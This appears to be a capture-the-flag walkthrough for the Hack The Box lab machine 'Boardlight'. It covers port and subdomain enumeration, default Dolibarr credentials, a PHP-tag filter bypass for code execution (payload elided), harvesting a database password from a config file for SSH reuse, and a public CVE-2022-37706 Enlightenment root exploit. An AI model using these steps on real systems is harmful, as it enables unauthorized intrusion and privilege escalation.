---
name: Boardlight
difficulty: Easy
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/7768afed979c9abe917b0c20df49ceb8.png
active: false
---

Start off with an nmap:
```bash
$ nmap -sV -sC -vv -p- -oA nmap/boardlight boardlight.htb
```

```bash
Nmap scan report for boardlight.htb (10.129.145.187)
Host is up, received syn-ack (0.060s latency).
Scanned at 2024-05-26 03:30:30 EDT for 41s
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

If we go and visit [http://boardlight.htb](http://boardlight.htb), perform some basic enumeration we eventually find at the bottom: `© 2020 All Rights Reserved By Board.htb`.

We can add this domain to our `/etc/hosts` and start doing more enumeration. If we run a vHost fuzz we can find a subdomain:
```bash
$ ffuf -u http://board.htb/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -o ffuf.out -H "Host: FUZZ.board.htb" -fc 301 -ac

crm                     [Status: 200, Size: 6360, Words: 397, Lines: 150, Duration: 80ms]
cig-bin                 [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 57ms]
```

[http://crm.board.htb](http://crm.board.htb) brings us to a login panel for something called `Dolibarr v17.0.0`. The credentials are simply `admin` `admin`.

Theres not many things to interact with, but getting an RCE is pretty straight forward.

1. Create new website
2. Add a new page
3. Edit the HTML source
4. Add php payload and save (bypass php restriction by using "PHP"):

```html
<!-- Enter here your HTML content. Add a section with an id tag and tag contenteditable="true" if you want to use the inline editor for the content  -->
<section id="mysection1" contenteditable="true">
    <?PHP ...payload ?>
</section>
```

# User www-data

Now that we have a shell we can start with running linpeas. We don't find a whole lot, there is a mysql db running.

After a lot of enumerating and trying different greps, we can find a user/pass in `/var/www/html/crm.board.htb/htdocs/conf/conf.php`
```bash
$dolibarr_main_db_host='localhost';
$dolibarr_main_db_port='3306';
$dolibarr_main_db_name='dolibarr';
$dolibarr_main_db_prefix='llx_';
$dolibarr_main_db_user='dolibarrowner';
$dolibarr_main_db_pass='serverfun2$2023!!'
```

# User larissa

With these credentials we can ssh into `larissa@boardlight.htb`

```bash
$ ssh larissa@boardlight.htb
larissa@boardlight.htb's password: serverfun2$2023!!
```

When you run linpeas you won't find a whole lot, sudo is on a version vulnerable to "Baron Samedit" but its been patched already.

If we grep for "light" in linpeas, you'll find these root binaries:
```bash
$ grep -i "light" ./linpeas.out
-rwsr-xr-x 1 root root 27K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys (Unknown SUID binary!)
-rwsr-xr-x 1 root root 15K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_ckpasswd (Unknown SUID binary!)
-rwsr-xr-x 1 root root 15K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_backlight (Unknown SUID binary!)
-rwsr-xr-x 1 root root 15K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/modules/cpufreq/linux-gnu-x86_64-0.23.1/freqset (Unknown SUID binary!)
type=EXECVE msg=audit(1716882284.112:387890): argc=3 a0="ls" a1="-lahtr" a2="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_ckpasswd"
```

If you look up "enlightenment" you'll find CVE-2022-37706 with a POC available: [https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit](https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit)

With this we can escalate our privlidges
```bash
$ ./exploit.sh
CVE-2022-37706
[*] Trying to find the vulnerable SUID file...
[*] This may take few seconds...
[+] Vulnerable SUID binary found!
[+] Trying to pop a root shell!
[+] Enjoy the root shell :)
mount: /dev/../tmp/: can't find in /etc/fstab.
# whoami
root
```
